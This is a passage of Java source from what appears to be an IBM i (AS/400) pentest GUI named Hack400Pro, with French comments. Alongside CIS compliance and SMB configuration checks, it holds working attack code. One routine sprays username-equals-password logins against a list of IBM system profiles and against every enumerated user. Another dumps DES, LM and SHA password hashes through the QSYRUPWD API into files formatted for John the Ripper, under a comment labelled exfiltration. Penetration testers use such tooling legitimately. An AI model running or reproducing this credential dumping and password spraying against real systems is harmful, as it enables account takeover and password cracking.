                            if (a == null || b == null || !a.trim().equalsIgnoreCase(b.trim())) mauvaises++;
                        }
                        if (lignes == attendusLignes && mauvaises == 0) {
                            conformes++;
                            log("[+] CIS " + c.id + " " + c.titre + " : " + lignes + " groupe(s) au niveau courant (conforme)");
                        } else {
                            nonConformes++;
                            log("[!] CIS " + c.id + " " + c.titre + " : " + lignes + " ligne(s) trouvée(s), "
                                    + mauvaises + " non à jour (attendu : " + attendusLignes + " groupes à jour)");
                        }
                    } else if (c.type == NET_SQL_VIDE) {
                        int lignes = 0;
                        String premiere = null;
                        while (rs.next()) {
                            if (lignes == 0) premiere = rs.getString(1);
                            lignes++;
                        }
                        if (lignes == 0) {
                            conformes++;
                            log("[+] CIS " + c.id + " " + c.titre + " : conforme (" + c.attendu + ")");
                        } else {
                            nonConformes++;
                            log("[!] CIS " + c.id + " " + c.titre + " : " + lignes + " élément(s) non conforme(s), ex. "
                                    + (premiere == null ? "" : premiere.trim()) + " (attendu : " + c.attendu + ")");
                        }
                    } else {
                        java.util.Map<String, String> valeurs = new java.util.HashMap<>();
                        if (rs.next()) {
                            java.sql.ResultSetMetaData md = rs.getMetaData();
                            for (int i = 1; i <= md.getColumnCount(); i++) {
                                valeurs.put(md.getColumnLabel(i).toUpperCase(), String.valueOf(rs.getString(i)).trim());
                            }
                        }
                        boolean ok = !valeurs.isEmpty();
                        StringBuilder constate = new StringBuilder();
                        for (String paire : c.attendu.split(",")) {
                            String[] kv = paire.split("=", 2);
                            String reel = valeurs.get(kv[0]);
                            if (constate.length() > 0) constate.append(", ");
                            constate.append(kv[0]).append('=').append(reel);
                            if (reel == null || !reel.equalsIgnoreCase(kv[1])) ok = false;
                        }
                        if (ok) {
                            conformes++;
                            log("[+] CIS " + c.id + " " + c.titre + " : " + constate + " (conforme)");
                        } else {
                            nonConformes++;
                            log("[!] CIS " + c.id + " " + c.titre + " : " + constate + " (attendu : " + c.attendu + ")");
                        }
                    }
                }
            } catch (Exception ex) {
                erreurs++;
                log("[-] CIS " + c.id + " " + c.titre + " : " + ex.getMessage());
            }
        }
        try { if (conn != null) conn.close(); } catch (SQLException ignored) { }
        log("[*] CIS 4 à 6 : " + conformes + " conformes, " + nonConformes + " non conformes, "
                + manuel + " à vérifier manuellement, " + erreurs + " erreurs");
    }

    // Lit sshd_config dans l'IFS et renvoie les lignes utiles (sans commentaires ni lignes vides), ou null
    private java.util.List<String> lireSshdConfig(Connection conn) {
        java.util.List<String> lignes = new java.util.ArrayList<>();
        try (PreparedStatement ps = conn.prepareStatement("SELECT * FROM TABLE(QSYS2.IFS_READ(?)) X")) {
            ps.setString(1, SSHD_CONFIG);
            try (ResultSet rs = ps.executeQuery()) {
                java.sql.ResultSetMetaData md = rs.getMetaData();
                int colLigne = md.getColumnCount();
                for (int i = 1; i <= md.getColumnCount(); i++) {
                    if ("LINE".equalsIgnoreCase(md.getColumnLabel(i))) colLigne = i;
                }
                while (rs.next()) {
                    String l = rs.getString(colLigne);
                    if (l == null) continue;
                    l = l.trim();
                    if (l.isEmpty() || l.startsWith("#")) continue;
                    lignes.add(l);
                }
            }
            return lignes;
        } catch (SQLException ex) {
            log("[-] Lecture de sshd_config impossible (QSYS2.IFS_READ) : " + ex.getMessage());
            return null;
        }
    }

    // attendu : valeur exacte, "<=N" ou "A..B" (entiers)
    private static boolean cisValeurDans(String valeur, String attendu) {
        if (attendu.startsWith("<=") || attendu.contains("..")) {
            try {
                int v = Integer.parseInt(valeur.trim());
                if (attendu.startsWith("<=")) return v <= Integer.parseInt(attendu.substring(2).trim());
                String[] b = attendu.split("\\.\\.");
                return v >= Integer.parseInt(b[0].trim()) && v <= Integer.parseInt(b[1].trim());
            } catch (NumberFormatException e) {
                return false;
            }
        }
        return valeur.trim().equalsIgnoreCase(attendu);
    }


    private void scanDefaultPasswords() {
        if (system == null) return;
        new Thread(() -> {
            try {
                log("--- Testing for default passwords (USRPRF == PWD) ---");
                String[] targets = {
                    // --- Admins / Support / Base ---
                    "QSECOFR", "QSRV", "QPGMR", "QSYSOPR", "QUSER", "QDFTOWN", "QSYS", 

                    // --- Serveurs Web / Réseau / Communications ---
                    "QTMHHTTP", "QTMHHTP1", "QTMTADVP", "QDIRSRV", "QDIST", "QDNS", "QTCP", "QTFTP", 
                    "QNTP", "QRJE", "QSNADS", "QTMTWSG", "QGATE",

                    // --- Autres profils systèmes IBM standards ajoutés ---
                    "QAUTPROF", "QCLUMGT", "QCLUSTER", "QCOLSRV", "QDBSHR", "QDBSHRDO", "QDLFM", 
                    "QDOC", "QDSNX", "QEJB", "QFNC", "QLPAUTO", "QLPINSTALL", "QMQM", "QMQMADM", 
                    "QMSF", "QNETSPLF", "QNFSANON", "QNOTES", "QPEX", "QPM400", "QPRJOWN", 
                    "QSPL", "QSPLJOB", "QSQBRMS", "QSRVBAS", "QSVCDRCTR", "QTMPLPD", "QTSTR", 
                    "QUMB", "QYPSJSVR", "QYPUOWN",

                    // --- Profils spécifiques / Applicatifs identifiés ---
                    "ACM", "CFT", "FTP", "QUESERVICES"
                };
                for (String user : targets) {
                    try {
                        AS400 test = new AS400(txtHost.getText(), user, user);
                        test.validateSignon();
                        log("[!] " + user + " has default password!");
                    } catch (Exception e) { /* Login failed, which is good */ }
                }
                log("[+] Default password scan finished.");
            } catch (Exception ex) { log("[-] Scan Error."); }
        }).start();
    }


    private void listLibraries() {
        if (system == null) return;
        try {
            log("--- Listing user libraries ---");
            Connection conn = new AS400JDBCDriver().connect(system);
            ResultSet rs = conn.createStatement().executeQuery(
                "SELECT SCHEMA_NAME, SCHEMA_TEXT FROM QSYS2.SYSSCHEMAS WHERE SCHEMA_NAME NOT LIKE 'Q%'");
            while (rs.next()) {
                log("LIB: " + rs.getString(1) + " - " + rs.getString(2));
            }
            conn.close();
        } catch (Exception ex) { log("[-] Lib Error: " + ex.getMessage()); }
    }

    public void getPasswordHash(String userName) {
        try {
            if (globalQpwdLvl == -1) {
                globalQpwdLvl = ((Integer)new SystemValue(system, "QPWDLVL").getValue()).intValue();
                String ip = txtHost.getText().replace(".", "_");
                
                // Initialisation des 4 fichiers distincts
                writerDES = new PrintWriter(new BufferedWriter(new FileWriter("DES-" + ip + "-dump.txt", true)));
                writerLM = new PrintWriter(new BufferedWriter(new FileWriter("LM-" + ip + "-dump.txt", true)));
                writerSHA_UC = new PrintWriter(new BufferedWriter(new FileWriter("SHA-UC-" + ip + "-dump.txt", true)));
                writerSHA_MC = new PrintWriter(new BufferedWriter(new FileWriter("SHA-MC-" + ip + "-dump.txt", true)));
                
                log("[*] System QPWDLVL: " + globalQpwdLvl);
                log("[*] Output files : HASH-" + ip + "-dump.txt");
            }

            String userNameAS400 = String.format("%-10s", userName.toUpperCase());
            ProgramParameter[] qsyrupwdParms = new ProgramParameter[5];
            AS400Bin4 bin4 = new AS400Bin4();
            
            qsyrupwdParms[0] = new ProgramParameter(2000);
            qsyrupwdParms[1] = new ProgramParameter(bin4.toBytes(2000));
            qsyrupwdParms[2] = new ProgramParameter(new AS400Text(8).toBytes("UPWD0100"));
            qsyrupwdParms[3] = new ProgramParameter(new AS400Text(10).toBytes(userNameAS400));
            qsyrupwdParms[4] = new ProgramParameter(bin4.toBytes(0));

            ProgramCall qsyrupwd = new ProgramCall(system, "/QSYS.LIB/QSYRUPWD.PGM", qsyrupwdParms);
            qsyrupwd.setThreadSafe(false);

            if (qsyrupwd.run()) {
                byte[] receiverVariable = qsyrupwdParms[0].getOutputData();
                
                AS400DataType[] dataTypeArray = { new AS400Bin4(), new AS400Bin4(), new AS400Text(10), new AS400Text(500) };
                AS400Structure returnedDataConverter = new AS400Structure(dataTypeArray);
                Object[] qsyrupwdInfo = (Object[]) returnedDataConverter.toObject(receiverVariable, 0);
                
                // Extraction du bloc 500 en Hexadécimal
                byte[] rawHashData = new AS400Text(500).toBytes(qsyrupwdInfo[3].toString());
                String fullHex = bytesToHex(rawHashData);

                // --- EXFILTRATION PAR TYPE ---
                // 1. DES (Offsets 2-18) -> Format John: USER:$as400des$USER*HASH
                String des = fullHex.substring(2, 18);
                if (!des.startsWith("4040") && !des.startsWith("0000")) {
                    writerDES.println(userName.toUpperCase() + ":$as400des$" + userName.toUpperCase() + "*" + des);
                    writerDES.flush();
                }

                // 2. LM HASH (Offsets 34-66) -> Format Brut: USER:HASH
                String lm = fullHex.substring(34, 66);
                if (!lm.startsWith("4040") && !lm.startsWith("0000")) {
                    writerLM.println(userName.toUpperCase() + ":" + lm);
                    writerLM.flush();
                }

                // 3. SHA-MC (Offsets 70-110) -> Format John: USER:$as400ssha1$HASH$USER
                String mc = fullHex.substring(70, 110);
                if (!mc.startsWith("4040") && !mc.startsWith("0000")) {
                    writerSHA_MC.println(userName.toUpperCase() + ":$as400ssha1$" + mc + "$" + userName.toUpperCase());
                    writerSHA_MC.flush();
                }

                // 4. SHA-UC (Offsets 110-150) -> Format John: USER:$as400ssha1$HASH$USER
                String uc = fullHex.substring(110, 150);
                if (!uc.startsWith("4040") && !uc.startsWith("0000")) {
                    writerSHA_UC.println(userName.toUpperCase() + ":$as400ssha1$" + uc + "$" + userName.toUpperCase());
                    writerSHA_UC.flush();
                }
            }
        } catch (Exception e) {
            log("[-] Error " + userName + ": " + e.getMessage());
        }
    }

    private void auditSMB() {
        if (system == null) { log("[-] Connect first."); return; }
        try {
            log("[*] Performing Deep Binary Audit of NetServer Configuration...");

            String configPath = "/QIBM/UserData/OS400/NetServer/QZLSSET";
            IFSFile configFile = new IFSFile(system, configPath);

            log("--------------------------------------------------");
            log("EVIDENCE: SMB SECURITY CONFIGURATION");
            log("--------------------------------------------------");

            if (!configFile.exists()) {
                log("[!] STATUS: Configuration file NOT FOUND.");
                log("[!] RISK: NetServer uses OS factory defaults (Vulnerable).");
            } else {
                // Lecture binaire du fichier de config
                IFSFileInputStream fis = new IFSFileInputStream(system, configPath);
                byte[] cfg = new byte[256];
                fis.read(cfg);
                fis.close();

                // 1. Encryption (Offset 124)
                if (cfg.length > 124) {
                    byte encFlag = cfg[124];
                    String encryptionStatus = (encFlag == (byte)0x01) ? "REQUIRED (Secure)" : "DISABLED (Vulnerable)";
                    log("SMB Encryption Status   : " + encryptionStatus + " [Hex: " + String.format("%02X", encFlag) + "]");
                }

                // 2. LanManager Auth (Offset 28)
                byte lmFlag = cfg[28];
                log("Allow LM Authentication : " + (lmFlag == (byte)0xF1 ? "YES (Vulnerable)" : "NO") + " [Hex: " + String.format("%02X", lmFlag) + "]");
            }

            // --- 3. Analyse des Protocoles (Fallback Variables d'env) ---
            log("[*] Checking Protocol Enforcement (Environment Variables):");
            
            // On nettoie/crée le fichier temporaire via QSH
            executeClCommandInternal("QSH CMD('echo \"MIN: $QIBM_ZLS_SMB_MIN_PROTOCOL\" > /tmp/cogiceo/smb_env.txt && echo \"MAX: $QIBM_ZLS_SMB_MAX_PROTOCOL\" >> /tmp/cogiceo/smb_env.txt')");
            
            // Lecture du résultat
            readAndLogFile("/tmp/cogiceo/smb_env.txt");

            log("--------------------------------------------------");
            log("[i] Analysis Summary:");
            log("- No specific MIN_PROTOCOL found? -> SMBv1 is likely ACTIVE.");
            log("- No configuration file?         -> Default insecure settings applied.");
            log("--------------------------------------------------");

        } catch (Exception ex) {
            log("[-] SMB Deep Audit Error: " + ex.getMessage());
        }
    }

    // Helper pour lire le fichier de log temporaire créé par QSH
    private void readAndLogFile(String path) {
        try {
            IFSFile f = new IFSFile(system, path);
            if (f.exists()) {
                BufferedReader br = new BufferedReader(new IFSFileReader(f));
                String line;
                while ((line = br.readLine()) != null) {
                    if (!line.trim().isEmpty()) log("  > " + line);
                }
                br.close();
                f.delete(); // Nettoyage
            } else {
                log("  > No specific SMB restrictions found (Defaults active).");
            }
        } catch (Exception e) {}
    }

    // Petite méthode helper pour les appels internes
    private void executeClCommandInternal(String cmdText) {
        try {
            CommandCall cc = new CommandCall(system);
            cc.setThreadSafe(false);
            cc.run(cmdText);
        } catch (Exception e) {}
    }

    private void checkAllDefaultPasswords() {
        if (system == null) { log("[-] Connect first."); return; }
        
        log("[*] Starting default password check (USER == PWD)...");
        int vulnerableCount = 0;
        int totalScanned = 0;

        try {
            // Utilisation de UserList qui hérite du contexte swappé (BARD)
            UserList uList = new UserList(system);
            Enumeration users = uList.getUsers();

            log("--- SCAN DEFAULT PASSWORDS USER==PASS ---");
            
            while (users.hasMoreElements()) {
                User u = (User) users.nextElement();
                String userName = u.getName().trim();
                totalScanned++;

                try {
                    // Tentative de connexion : User = Password
                    // On crée un objet temporaire pour le test
                    AS400 testSystem = new AS400(txtHost.getText(), userName, userName);
                    
                    // validateSignon() retourne l'ID de l'utilisateur si succès
                    testSystem.validateSignon();
                    
                    log("[!!!] " + userName + " uses default password.");
                    vulnerableCount++;
                    
                    // Optionnel : déconnecter pour libérer les ressources
                    testSystem.disconnectAllServices();
                    
                } catch (AS400SecurityException sEx) {
                    // Échec normal (MDP différent de l'USER) - On ne logue rien pour ne pas polluer
                } catch (Exception ex) {
                    // Autres erreurs (compte désactivé, etc.)
                }
                
            }
            
            log("--- SCAN COMPLETE ---");
            log("[+] Users scanned: " + totalScanned);
            log("[!] " + vulnerableCount + " vulnerable accounts");

        } catch (Exception ex) {
            log("[-] Scan Error: " + ex.getMessage());
        }
    }


    public static void main(String[] args) {
        SwingUtilities.invokeLater(() -> new Hack400Pro().setVisible(true));
    }
}